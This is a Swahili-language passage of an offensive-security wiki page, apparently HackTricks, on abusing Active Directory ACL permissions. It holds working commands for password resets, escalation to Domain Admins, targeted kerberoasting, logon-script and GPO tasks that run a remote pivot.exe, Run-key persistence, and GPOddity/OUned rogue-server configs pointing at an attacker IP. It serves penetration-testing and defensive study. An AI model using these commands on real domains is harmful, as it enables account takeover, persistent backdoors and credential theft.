# <span class="translation-source-anchor" id="abusing-active-directory-aclsaces"></span>Matumizi mabaya ya ACL/ACE za Active Directory

{{#include ../../../banners/hacktricks-training.md}}

**Ukurasa huu ni muhtasari wa mbinu kutoka** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces) **na** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)**. Kwa maelezo zaidi, angalia makala asilia.**<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

## BadSuccessor


{{#ref}}
BadSuccessor.md
{{#endref}}

Kwa matumizi mabaya ya ACL za vitu vilivyofutwa na kufufua akaunti, angalia [Ufufuaji wa AD Recycle Bin](../privileged-groups-and-token-privileges.md#reanimating-a-deleted-account-through-delegated-acls).

## <span class="translation-source-anchor" id="genericall-rights-on-user"></span>**Haki za GenericAll kwenye Mtumiaji**

Ruhusa hii humpa mshambulizi udhibiti kamili wa akaunti ya mtumiaji lengwa. Baada ya kuthibitisha haki za `GenericAll` kwa kutumia amri ya `Get-ObjectAcl`, mshambulizi anaweza:

- **Badilisha Nenosiri la Lengo**: Kwa kutumia `net user <username> <password> /domain`, mshambulizi anaweza kuweka upya nenosiri la mtumiaji.
- Kutoka Linux, unaweza kufanya vivyo hivyo kupitia SAMR kwa kutumia Samba `net rpc`:<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Reset target user's password over SAMR from Linux
net rpc password <samAccountName> '<NewPass>' -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

- **Ikiwa akaunti imezimwa, futa alama ya UAC**: `GenericAll` huruhusu kuhariri `userAccountControl`. Kutoka Linux, BloodyAD inaweza kuondoa alama ya `ACCOUNTDISABLE`:<sup>[[8]](#references)[[10]](#references)</sup>

```bash
bloodyAD --host <dc_fqdn> -d <domain> -u <user> -p '<pass>' remove uac <samAccountName> -f ACCOUNTDISABLE
```

- **Kerberoasting Lengwa**: Weka SPN kwenye akaunti ya mtumiaji ili iweze kushambuliwa kwa kerberoasting, kisha tumia Rubeus na targetedKerberoast.py kutoa na kujaribu kuvunja heshi za tiketi ya kutoa tiketi (TGT).

```bash
Set-DomainObject -Credential $creds -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}
.\Rubeus.exe kerberoast /user:<username> /nowrap
Set-DomainObject -Credential $creds -Identity <username> -Clear serviceprincipalname -Verbose
```

- **ASREPRoasting Lengwa**: Zima uthibitishaji wa awali kwa mtumiaji, na kufanya akaunti yake iwe hatarini kwa ASREPRoasting.

```bash
Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
```

- **Vitambulisho Fiche / Kiungo cha Kitambulisho cha Ufunguo**: Ukiwa na `GenericAll` kwa mtumiaji, unaweza kuongeza kitambulisho kinachotegemea cheti na kuthibitisha utambulisho wako kana kwamba wewe ndiye mtumiaji huyo bila kubadilisha nenosiri lake. Angalia:

{{#ref}}
shadow-credentials.md
{{#endref}}

## <span class="translation-source-anchor" id="genericall-rights-on-group"></span>**Haki za GenericAll kwenye Kikundi**

Ruhusa hii humwezesha mshambulizi kubadilisha uanachama wa vikundi ikiwa ana haki za `GenericAll` kwenye kikundi kama vile `Domain Admins`. Baada ya kutambua jina bainifu la kikundi kwa kutumia `Get-NetGroup`, mshambulizi anaweza:

- **Jiongeze kwenye Kikundi cha Domain Admins**: Hili linaweza kufanywa kwa kutumia amri za moja kwa moja au moduli kama Active Directory au PowerSploit.

```bash
net group "domain admins" spotless /add /domain
Add-ADGroupMember -Identity "domain admins" -Members spotless
Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"
```

- Kutoka Linux, unaweza pia kutumia BloodyAD kujiongeza kwenye vikundi vyovyote ikiwa una haki za GenericAll/Write za uanachama juu yake. Ikiwa kikundi lengwa kimewekwa ndani ya “Remote Management Users”, utapata mara moja ufikiaji wa WinRM kwenye seva pangishi zinazotumia kikundi hicho:<sup>[[8]](#references)</sup>

```bash
# Linux tooling example (BloodyAD) to add yourself to a target group
bloodyAD --host <dc-fqdn> -d <domain> -u <user> -p '<pass>' add groupMember "<Target Group>" <user>

# If the target group is member of "Remote Management Users", WinRM becomes available
netexec winrm <dc-fqdn> -u <user> -p '<pass>'
```

## <span class="translation-source-anchor" id="genericall--genericwrite--write-on-computeruser"></span>**GenericAll / GenericWrite / Write kwenye Kompyuta/Mtumiaji**

Kuwa na mojawapo ya ruhusa hizi kwenye kifaa cha kompyuta au akaunti ya mtumiaji kunaruhusu:

- **Ukabidhi wa Kerberos wenye Vikwazo unaotegemea Rasilimali**: Huwezesha kutwaa udhibiti wa kifaa cha kompyuta.
- **Vitambulisho Fiche**: Tumia mbinu hii kuiga utambulisho wa akaunti ya kompyuta au mtumiaji kwa kutumia vibaya ruhusa za kuunda vitambulisho fiche.

## <span class="translation-source-anchor" id="moving-an-object-into-inherited-ou-permissions"></span>Kuhamisha kifaa kwenye ruhusa za OU zilizorithiwa

Njia inaweza kuchanganya **haki za kuhamisha akaunti** na **haki za uandishi zilizorithiwa kutoka kwa OU lengwa**, hata wakati hakuna mojawapo ya huluki zinazoweza kurekebisha awali sifa nyeti za akaunti. Thibitisha ruhusa za kuhamisha za kitu chanzo na `CreateChild` kwenye lengwa, hamisha kitu, kisha kagua tena DACL yake inayotumika. Kwa mfano, `Set-DomainObjectDN -Identity <user> -DestinationDN 'OU=<destination>,DC=<domain>,DC=<tld>'` ya powerview.py humhamisha mtumiaji; kisha kikundi kinachodhibitiwa chenye `GenericWrite` iliyorithiwa kwenye OU hiyo kinaweza kuongeza [kitambulisho kivuli](shadow-credentials.md). Kuhamisha hakutengenezi haki iliyorithiwa yenyewe.<sup>[[18]](#references)</sup>

Ikiwa una `GenericAll` kwenye OU lakini hakuna ACE inayofaa iliyorithiwa, `bloodyAD --host <dc> -d <domain> -k add genericAll 'OU=<destination>,DC=<domain>,DC=<tld>' <controlled-user>` inaweza kuongeza moja kwa vizao vyake. Jaribu akaunti lengwa kando: **akaunti zinazolindwa na AdminSDHolder zimezimwa urithi**, kwa hiyo ACE ya OU inaweza kuathiri watumiaji wa kawaida lakini isifanye kazi kwa mtumiaji anayelindwa. Tazama [AdminSDHolder na SDProp](../privileged-groups-and-token-privileges.md#adminsdholder-group).<sup>[[18]](#references)</sup>

Njia tofauti ya matumizi mabaya hutokea wakati hati ya upendeleo ya kusafisha iliyopangwa huchagua OU kulingana na ACE zinazoathiriwa na mshambulizi, kisha inaendesha `Set-ADObject -Clear adminCount` **na** `$acl.SetAccessRuleProtection($False, $False)` kwa vizao vyake. Ikiwa unaweza kurekebisha DACL ya OU, ipe kikundi kinachokaguliwa na hati ACE inayohitajika ya `ExtendedRight` au `GenericAll`; thibitisha kando kuwa unaweza kuanzisha kazi hiyo. Kisha kazi hiyo ya upendeleo inaweza kurejesha urithi kwenye akaunti iliyokuwa imelindwa hapo awali, na hivyo kuruhusu ACE ya OU kutumika. Thibitisha hati halisi, ruhusa ya kichochezi na DACL itakayotokana; kufuta `adminCount` pekee hakuwashi tena urithi, na SDProp inaweza kulinda tena akaunti ambazo zimesalia kwenye vikundi vinavyolindwa.<sup>[[18]](#references)</sup>

## <span class="translation-source-anchor" id="writeproperty-on-group"></span>**WriteProperty kwenye Kikundi**

Ikiwa mtumiaji ana haki za `WriteProperty` kwenye vitu vyote vya kikundi mahususi (kwa mfano, `Domain Admins`), anaweza:

- **Kujiongeza kwenye Kikundi cha Domain Admins**: Hili linawezekana kwa kuchanganya amri za `net user` na `Add-NetGroupUser`; mbinu hii huruhusu kupandisha marupurupu ndani ya kikoa.

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="self-self-membership-on-group"></span>**Self (Uanachama wa Kujiongeza) kwenye Kikundi**

Haki hii huwawezesha washambulizi kujiongeza kwenye vikundi mahususi, kama vile `Domain Admins`, kupitia amri zinazobadilisha uanachama wa kikundi moja kwa moja. Mfuatano ufuatao wa amri huruhusu kujiongeza:

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="writeproperty-self-membership"></span>**WriteProperty (Uanachama wa Kujiongeza)**

Hii ni haki inayofanana, inayowawezesha washambulizi kujiongeza moja kwa moja kwenye vikundi kwa kurekebisha sifa za kikundi ikiwa wana haki ya `WriteProperty` kwenye vikundi hivyo. Uthibitishaji na utekelezaji wa haki hii hufanywa kwa kutumia:

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
net group "domain admins" spotless /add /domain
```

## **ForceChangePassword**

Kuwa na `ExtendedRight` kwenye mtumiaji kwa `User-Force-Change-Password` huruhusu kuweka upya nywila bila kujua nywila ya sasa. Kuthibitisha haki hii na kuitumia vibaya kunaweza kufanywa kupitia PowerShell au zana mbadala za mstari wa amri, zinazotoa njia kadhaa za kuweka upya nywila ya mtumiaji, zikiwemo vipindi shirikishi na amri za mstari mmoja kwa mazingira yasiyo shirikishi. Amri hizo hutofautiana kuanzia miito rahisi ya PowerShell hadi kutumia `rpcclient` kwenye Linux, zikionyesha utofauti wa njia za mashambulizi.

```bash
Get-ObjectAcl -SamAccountName delegate -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainUserPassword -Identity delegate -Verbose
Set-DomainUserPassword -Identity delegate -AccountPassword (ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose
```

```bash
rpcclient -U KnownUsername 10.10.10.192
> setuserinfo2 UsernameChange 23 'ComplexP4ssw0rd!'
```

## <span class="translation-source-anchor" id="writeowner-on-group"></span>**WriteOwner kwenye Kikundi**

Mshambulizi akigundua kuwa ana haki za `WriteOwner` kwenye kikundi, anaweza kubadilisha umiliki wa kikundi hicho na kujifanya mmiliki. Hili huwa na athari kubwa hasa kikundi husika kinapokuwa `Domain Admins`, kwa kuwa kubadilisha umiliki huruhusu udhibiti mpana zaidi wa sifa na uanachama wa kikundi. Mchakato huu unahusisha kutambua objekti sahihi kupitia `Get-ObjectAcl` na kisha kutumia `Set-DomainObjectOwner` kurekebisha mmiliki, kwa SID au jina.

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainObjectOwner -Identity S-1-5-21-2552734371-813931464-1050690807-512 -OwnerIdentity "spotless" -Verbose
Set-DomainObjectOwner -Identity Herman -OwnerIdentity nico
```

## <span class="translation-source-anchor" id="genericwrite-on-user"></span>**GenericWrite kwa User**

Ruhusa hii humwezesha mshambulizi kurekebisha sifa za mtumiaji. Hasa, akiwa na ufikiaji wa `GenericWrite`, mshambulizi anaweza kubadilisha njia ya hati ya kuingia ya mtumiaji ili kutekeleza hati hasidi mtumiaji anapoingia. Hili hufanywa kwa kutumia amri ya `Set-ADObject` kusasisha sifa ya `scriptpath` ya mtumiaji lengwa ili ielekeze kwenye hati ya mshambulizi.

```bash
Set-ADObject -SamAccountName delegate -PropertyName scriptpath -PropertyValue "\\10.0.0.5\totallyLegitScript.ps1"
```

ACE finyu zaidi ya `WriteProperty` inayotumika kwa [sifa ya `scriptPath` ya mtumiaji](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-ada3/c640630e-23ff-44e7-886f-16df9574039e) inaweza kutosha; `GenericWrite` haihitajiki. Unganisha ruhusa hiyo ya sifa na hati inayoweza kuandikwa iliyo chini ya `SYSVOL\<domain>\scripts` au mti wa `NETLOGON` wa kikoa, kisha tathmini iwapo kuna uwezekano mtumiaji lengwa ataingia na kufikia hati hiyo. Hati hutekelezwa katika muktadha wa mtumiaji huyo wakati wa kuingia. Kagua ACL zinazotumika za AD na faili/shiriki kando; ACE ya Allow inayolingana au saraka inayoweza kuandikwa pekee haithibitishi njia nzima.

## <span class="translation-source-anchor" id="genericwrite-on-group"></span>**GenericWrite kwa Group**

Kwa ruhusa hii, washambuliaji wanaweza kuchezea uanachama wa kikundi, kwa mfano kujiongeza wao au watumiaji wengine kwenye vikundi mahususi. Mchakato huu unahusisha kuunda objekti ya kitambulisho, kuitumia kuongeza au kuondoa watumiaji kwenye kikundi, na kuthibitisha mabadiliko ya uanachama kwa amri za PowerShell.

```bash
$pwd = ConvertTo-SecureString 'JustAWeirdPwd!$' -AsPlainText -Force
$creds = New-Object System.Management.Automation.PSCredential('DOMAIN\username', $pwd)
Add-DomainGroupMember -Credential $creds -Identity 'Group Name' -Members 'username' -Verbose
Get-DomainGroupMember -Identity "Group Name" | Select MemberName
Remove-DomainGroupMember -Credential $creds -Identity "Group Name" -Members 'username' -Verbose
```

- Kutoka Linux, Samba `net` inaweza kuongeza/kuondoa wanachama ukiwa na `GenericWrite` kwenye kikundi (inafaa wakati PowerShell/RSAT hazipatikani):<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Add yourself to the target group via SAMR
net rpc group addmem "<Group Name>" <user> -U <domain>/<user>%'<pass>' -S <dc_fqdn>
# Verify current members
net rpc group members "<Group Name>" -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

## **WriteDACL + WriteOwner**

Kumiliki objekti ya AD na kuwa na ruhusa za `WriteDACL` juu yake humwezesha mshambulizi kujipa mwenyewe ruhusa za `GenericAll` kwenye objekti hiyo. Hili hufanywa kupitia udanganyifu wa ADSI, unaowezesha udhibiti kamili wa objekti na uwezo wa kurekebisha uanachama wake wa kikundi. Licha ya hilo, kuna vikwazo unapojaribu kutumia ruhusa hizi kwa kutumia cmdlet za `Set-Acl` / `Get-Acl` za moduli ya Active Directory.<sup>[[4]](#references)[[7]](#references)</sup>

```bash
$ADSI = [ADSI]"LDAP://CN=test,CN=Users,DC=offense,DC=local"
$IdentityReference = (New-Object System.Security.Principal.NTAccount("spotless")).Translate([System.Security.Principal.SecurityIdentifier])
$ACE = New-Object System.DirectoryServices.ActiveDirectoryAccessRule $IdentityReference,"GenericAll","Allow"
$ADSI.psbase.ObjectSecurity.SetAccessRule($ACE)
$ADSI.psbase.commitchanges()
```

### <span class="translation-source-anchor" id="writedaclwriteowner-quick-takeover-powerview"></span>Uchukuaji wa haraka wa udhibiti kwa WriteDACL/WriteOwner (PowerView)

Ukiwa na `WriteOwner` na `WriteDacl` kwenye akaunti ya mtumiaji au huduma, unaweza kuchukua udhibiti kamili na kuweka upya nenosiri lake kwa kutumia PowerView bila kujua nenosiri la awali:

```powershell
# Load PowerView
. .\PowerView.ps1

# Grant yourself full control over the target object (adds GenericAll in the DACL)
Add-DomainObjectAcl -Rights All -TargetIdentity <TargetUserOrDN> -PrincipalIdentity <YouOrYourGroup> -Verbose

# Set a new password for the target principal
$cred = ConvertTo-SecureString 'P@ssw0rd!2025#' -AsPlainText -Force
Set-DomainUserPassword -Identity <TargetUser> -AccountPassword $cred -Verbose
```

Notes:
- Huenda ukahitaji kwanza kubadilisha mmiliki awe wewe mwenyewe ikiwa una `WriteOwner` pekee:

```powershell
Set-DomainObjectOwner -Identity <TargetUser> -OwnerIdentity <You>
```

- Thibitisha ufikiaji kwa kutumia itifaki yoyote (SMB/LDAP/RDP/WinRM) baada ya kuweka upya nenosiri.

## <span class="translation-source-anchor" id="replication-on-the-domain-dcsync"></span>**Replication kwenye Kikoa (DCSync)**

Shambulio la DCSync hutumia ruhusa mahususi za replication kwenye kikoa kujifanya Domain Controller na kusawazisha data, ikiwemo vitambulisho vya watumiaji. Mbinu hii yenye nguvu inahitaji ruhusa kama vile `DS-Replication-Get-Changes`, na kuwawezesha washambuliaji kutoa taarifa nyeti kutoka kwenye mazingira ya AD bila kufikia Domain Controller moja kwa moja.<sup>[[5]](#references)</sup> [**Pata maelezo zaidi kuhusu shambulio la DCSync hapa.**](../dcsync.md)

## Uwakilishi wa GPO <a href="#gpo-delegation" id="gpo-delegation"></a>

### <span class="translation-source-anchor" id="gpo-delegation-1"></span>Uwakilishaji wa GPO

Ufikiaji uliokabidhiwa wa kusimamia Group Policy Objects (GPOs) unaweza kuleta hatari kubwa za usalama. Kwa mfano, ikiwa mtumiaji kama vile `offense\spotless` amekabidhiwa haki za kusimamia GPO, anaweza kuwa na ruhusa kama **WriteProperty**, **WriteDacl** na **WriteOwner**. Ruhusa hizi zinaweza kutumiwa vibaya kwa madhumuni hasidi, kama ilivyobainishwa kwa kutumia PowerView: `bash Get-ObjectAcl -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-gpo-permissions"></span>Kuhesabu Ruhusa za GPO

Ili kubaini GPO zilizosanidiwa vibaya, cmdlet za PowerSploit zinaweza kuunganishwa. Hii hurahisisha kugundua GPO ambazo mtumiaji mahususi ana ruhusa ya kuzisimamia: `powershell Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`

**Kompyuta Zilizotumia Sera Fulani**: Inawezekana kubaini kompyuta ambazo GPO mahususi inatumika kwao, na hivyo kusaidia kuelewa ukubwa wa athari zinazoweza kutokea. `powershell Get-NetOU -GUID "{DDC640FF-634A-4442-BC2E-C05EED132F0C}" | % {Get-NetComputer -ADSpath $_}`

**Sera Zinazotumika kwenye Kompyuta Fulani**: Ili kuona sera zinazotumika kwenye kompyuta mahususi, unaweza kutumia amri kama vile `Get-DomainGPO`.

**Vitengo vya Shirika Vilivyotumia Sera Fulani**: Unaweza kutambua vitengo vya shirika (OU) vinavyoathiriwa na sera fulani kwa kutumia `Get-DomainOU`.

Unaweza pia kutumia zana ya [**GPOHound**](https://github.com/cogiceo/GPOHound) kuhesabu GPO na kutafuta matatizo ndani yake.

### <span class="translation-source-anchor" id="abuse-gpo---new-gpoimmediatetask"></span>Kutumia GPO Vibaya - New-GPOImmediateTask

GPO zilizosanidiwa vibaya zinaweza kutumiwa kutekeleza msimbo, kwa mfano, kwa kuunda kazi iliyoratibiwa ya kutekelezwa mara moja. Hii inaweza kufanywa ili kuongeza mtumiaji kwenye kikundi cha wasimamizi wa ndani kwenye mashine zilizoathiriwa, na hivyo kuinua marupurupu kwa kiasi kikubwa:

```bash
New-GPOImmediateTask -TaskName evilTask -Command cmd -CommandArguments "/c net localgroup administrators spotless /add" -GPODisplayName "Misconfigured Policy" -Verbose -Force
```

### <span class="translation-source-anchor" id="grouppolicy-module---abuse-gpo"></span>Moduli ya GroupPolicy - Kutumia GPO Vibaya

Moduli ya GroupPolicy, ikiwa imesakinishwa, huruhusu kuunda na kuunganisha GPO mpya, na kuweka mapendeleo kama vile thamani za sajili ili kutekeleza milango ya nyuma kwenye kompyuta zilizoathiriwa. Mbinu hii inahitaji GPO isasishwe na mtumiaji aingie kwenye kompyuta ili utekelezaji ufanyike:

```bash
New-GPO -Name "Evil GPO" | New-GPLink -Target "OU=Workstations,DC=dev,DC=domain,DC=io"
Set-GPPrefRegistryValue -Name "Evil GPO" -Context Computer -Action Create -Key "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" -ValueName "Updater" -Value "%COMSPEC% /b /c start /b /min \\dc-2\software\pivot.exe" -Type ExpandString
```

### <span class="translation-source-anchor" id="sharpgpoabuse---abuse-gpo"></span>SharpGPOAbuse - Kutumia GPO Vibaya

SharpGPOAbuse hutoa njia ya kutumia vibaya GPO zilizopo kwa kuongeza kazi au kurekebisha mipangilio bila kuhitaji kuunda GPO mpya. Zana hii inahitaji kurekebisha GPO zilizopo au kutumia zana za RSAT kuunda mpya kabla ya kutekeleza mabadiliko:

```bash
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Install Updates" --Author NT AUTHORITY\SYSTEM --Command "cmd.exe" --Arguments "/c \\dc-2\software\pivot.exe" --GPOName "PowerShell Logging"
```

### <span class="translation-source-anchor" id="force-policy-update"></span>Lazimisha Usasishaji wa Sera

Kwa kawaida, GPO husasishwa takriban kila dakika 90. Ili kuharakisha mchakato huu, hasa baada ya kufanya mabadiliko, amri ya `gpupdate /force` inaweza kutumiwa kwenye kompyuta lengwa kulazimisha sasisho la sera mara moja. Amri hii huhakikisha kuwa mabadiliko yoyote kwenye GPO yanatumika bila kusubiri mzunguko unaofuata wa usasishaji wa kiotomatiki.

### <span class="translation-source-anchor" id="under-the-hood"></span>Kwa Undani

Ukikagua Kazi Zilizoainishwa za GPO fulani, kama vile `Misconfigured Policy`, unaweza kuthibitisha kuongezwa kwa kazi kama vile `evilTask`. Kazi hizi huundwa kupitia hati au zana za mstari wa amri zinazolenga kurekebisha mienendo ya mfumo au kuinua marupurupu.

Muundo wa kazi hiyo, kama unavyoonyeshwa katika faili ya usanidi ya XML inayozalishwa na `New-GPOImmediateTask`, unaeleza maelezo mahususi ya kazi iliyoratibiwa—ikiwemo amri itakayotekelezwa na vichochezi vyake. Faili hii inaonyesha jinsi kazi zilizoratibiwa zinavyofafanuliwa na kusimamiwa ndani ya GPO, na hutoa njia ya kutekeleza amri au hati zozote kama sehemu ya utekelezaji wa sera.

### <span class="translation-source-anchor" id="users-and-groups"></span>Watumiaji na Vikundi

GPO huruhusu pia kubadilisha uanachama wa watumiaji na vikundi kwenye mifumo lengwa. Kwa kuhariri moja kwa moja faili za sera za Users and Groups, washambuliaji wanaweza kuongeza watumiaji kwenye vikundi vyenye mapendeleo ya juu, kama vile kikundi cha `administrators` cha ndani. Hili linawezekana kupitia kukasimu ruhusa za usimamizi wa GPO, zinazoruhusu kurekebisha faili za sera ili kuongeza watumiaji wapya au kubadilisha uanachama wa vikundi.

Faili ya usanidi ya XML ya Users and Groups inaeleza jinsi mabadiliko haya yanavyotekelezwa. Kwa kuongeza maingizo kwenye faili hii, watumiaji mahususi wanaweza kupewa mapendeleo ya juu kwenye mifumo iliyoathiriwa. Mbinu hii hutoa njia ya moja kwa moja ya kupandisha mapendeleo kwa kuchezea GPO.

Kwa mipangilio ya usalama kama vile uanachama wa kikundi cha ndani na haki za mtumiaji, kagua pia kiolezo cha GPO kilichotumika katika `Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf` na ACL ya saraka ya `SecEdit`. Saraka au faili inayoweza kuandikwa ni kidokezo cha ukaguzi: ufikiaji halisi wa share ya SYSVOL, ACL za deny na zilizorithiwa, ruhusa za kontena la Group Policy, wigo wa sera na uonyeshaji upya wa mteja bado ndivyo huamua kama mabadiliko yanaweza kutekelezwa. Kuwa mwanachama wa kikundi kinachoitwa “GPO Managers” pekee hakuthibitishi kuwa una haki za kuhariri. [Microsoft inaandika kuhusu njia hii ya kiolezo na mgawanyo kati ya kontena la Group Policy na kiolezo.](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gpsb/a600273b-75fc-4ce7-a1a3-ae221e102e91)

Zaidi ya hayo, mbinu nyingine za kutekeleza msimbo au kudumisha uwepo, kama vile kutumia hati za kuingia/kutoka, kurekebisha funguo za sajili kwa ajili ya programu zinazojiendesha, kusakinisha programu kupitia faili za .msi, au kuhariri usanidi wa huduma, zinaweza pia kuzingatiwa. Mbinu hizi hutoa njia mbalimbali za kudumisha ufikiaji na kudhibiti mifumo lengwa kwa kutumia vibaya GPO.

### <span class="translation-source-anchor" id="redirecting-gpcgpt-retrieval-to-authenticated-rogue-services"></span>Kuelekeza upya upatikanaji wa GPC/GPT kwenye huduma potovu zinazohitaji uthibitishaji

GPO inajumuisha **Kontena la Group Policy (GPC)** la LDAP lenye metadata na **Kiolezo cha Group Policy (GPT)** kinachohifadhiwa kwenye SMB chenye faili za sera. Wakati wa kuonyesha upya, mteja hufuata `gPLink` ya kontena, husoma GPC iliyorejelewa na `gPCFileSysPath` yake, kisha hupakua GPT kutoka kwenye njia hiyo ya UNC. Kwa hiyo, ufikiaji wa kuandika kwenye GPC yenyewe au kwenye `gPLink` ya OU, Site au Domain unaweza kutumiwa kuanzisha uchakataji wa sera wenye mapendeleo ya juu.<sup>[[12]](#references)[[13]](#references)[[14]](#references)[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gpcfilesyspath-poisoning-with-gpoddity"></span>Kuharibu `gPCFileSysPath` kwa kutumia GPOddity

Ikiwa principal inayodhibitiwa inaweza kuandika kwenye GPC lengwa (moja kwa moja au kupitia **relay ya NTLM kwa LDAP**), badilisha `gPCFileSysPath` iwe njia ya UNC inayopangishwa na mshambuliaji. [GPOddity](https://github.com/synacktiv/GPOddity) huendesha kiotomatiki mabadiliko ya LDAP na kuhudumia GPT hasidi iliyo na faili za sera zinazotumia moduli au Immediate Task ambayo mteja wa Group Policy huitekeleza kama `NT AUTHORITY\SYSTEM`.<sup>[[12]](#references)[[15]](#references)[[16]](#references)</sup>

Share ya SMB isiyohitaji uthibitishaji au isiyojali vitambulisho vya kuingia haitoshi kwenye wateja wa sasa wa Windows: SMB Secure Negotiate inahitaji uthibitisho kwamba uthibitishaji umefaulu, kwa hiyo huduma potovu lazima ithibitishe utambulisho wa kikoa, itoe ufunguo wa kipindi cha SMB na isaini majibu yake ipasavyo. Katika hali ya embedded, sanidi GPOddity kwa kutumia akaunti ya mashine inayodhibitiwa na ufunguo wake wa huduma, kisha uchague payload ya upande wa kompyuta au mtumiaji katika sehemu ya `[COMMANDS]`.<sup>[[15]](#references)[[16]](#references)</sup>

```ini
[SMB]
smb-mode=embedded
smb-machine=SCAPY$
smb-ip=<attacker_ip>
smb-nt=<machine_nt_hash>
smb-share=gpoddity
smb-iface=eth0
```

```bash
python3 gpoddity.py --config config.ini -v
```

**Kisa cha kipekee cha User GPO:** baada ya MS16-072, Windows bado huanzisha vipindi viwili vya SMB2 ndani ya **muunganisho huo huo wa TCP**: kipindi cha mtumiaji husoma `GPT.INI`, kisha kipindi cha akaunti ya kompyuta husoma usanidi unaotumika kama vile `ScheduledTasks.xml`. Kwa hiyo, seva potovu lazima ihifadhi hali za uthibitishaji, funguo za vipindi na funguo za kusaini kulingana na `SessionId` ya SMB2, wala si soketi pekee. Toleo lililorekebishwa la Scapy lililojumuishwa kwenye GPOddity/OUned hutekeleza hili kupitia `SMBStreamSocketMultiplexing` na `SMBServer` inayotambua multiplexing; vinginevyo, seva za Impacket/Scapy za kipindi kimoja hutumia tena hali isiyo sahihi ya kusaini na hushindwa kwenye sera za watumiaji.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gplink-poisoning-with-ouned"></span>Kuharibu `gPLink` kwa kutumia OUned

Kwa kutumia `WriteGPLink`, `GenericWrite` au udhibiti sawa kwenye OU, Site au Domain, mshambuliaji anaweza kuongeza kiungo ambacho DN ya GPC yake inahudumiwa na seva pangishi ya LDAP inayodhibitiwa na mshambuliaji. Mbinu hii ya msingi iliwasilishwa awali na Petros Koutroumpis; [OUned](https://github.com/synacktiv/OUned) huendesha kiotomatiki uandishi wa LDAP na mnyororo hasidi wa GPC/GPT.<sup>[[13]](#references)[[14]](#references)[[17]](#references)</sup>

```text
[LDAP://cn={7B7D6B23-26F8-4E4B-AF23-F9B9005167F6},cn=policies,cn=system,DC=attacker,DC=corp,DC=com;0]
```

Mwathiriwa kwanza hujithibitisha kwa huduma hasidi ya LDAP na kupokea GPC ambayo `gPCFileSysPath` yake inaelekeza kwenye huduma hasidi ya SMB; kisha hujithibitisha kwa SMB na kutumia GPT iliyotolewa. Kwa hiyo, OUned inahitaji akaunti yenye LDAP SPN, akaunti ya mashine yenye HOST SPN ya SMB (akaunti hiyo hiyo ya mashine inaweza kutimiza mahitaji yote mawili), na utatuzi wa DNS au uelekezaji wa kurudi nyuma unaopeleka milango 389 na 445 kwenye seva pangishi ya opereta.<sup>[[15]](#references)[[17]](#references)</sup>

```bash
python3 OUned.py --config config.ini -v
```

Seva ya LDAP iliyopachikwa ya Scapy ya OUned huthibitisha Kerberos/SPNEGO kwa kutumia ufunguo halisi wa huduma inayodhibitiwa na kutoa data holela ya GPC kutoka JSON. Ufunguo tupu wa JSON huwakilisha rootDSE, viambishi awali vya `base64:` huwakilisha thamani za mfumo wa jozi, na seva inasaidia kuongeza/kufuta/kurekebisha/kutafuta pamoja na utafutaji wa `BASE`, `LEVEL` na `SUBTREE`; inaweza kujadiliana bila ulinzi, kwa uadilifu au kwa usiri. Hii hufanya huduma iweze kutumiwa tena wakati kipengele kingine cha Windows kinafuata rejeleo la LDAP linalodhibitiwa na mshambulizi lakini kinahitaji LDAP iliyothibitishwa.<sup>[[15]](#references)</sup>

Usidhani kwamba kusawazisha nenosiri la akaunti kwenye kikoa bandia huzalisha upya kila ufunguo wa Kerberos: RC4 hutokana na nenosiri, ilhali AES string-to-key pia hutumia chumvi inayotokana na jina la seva pangishi/kikoa la principal. Kutoa ufunguo halisi wa AES wa akaunti kwa `KerberosSSP` huepusha kulazimisha RC4 kupitia mabadiliko yanayotambulika kwenye `msDS-SupportedEncryptionTypes` ya akaunti ya mashine inayoweza kujibadilisha yenyewe.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-pivots"></span>Viashiria vya utambuzi

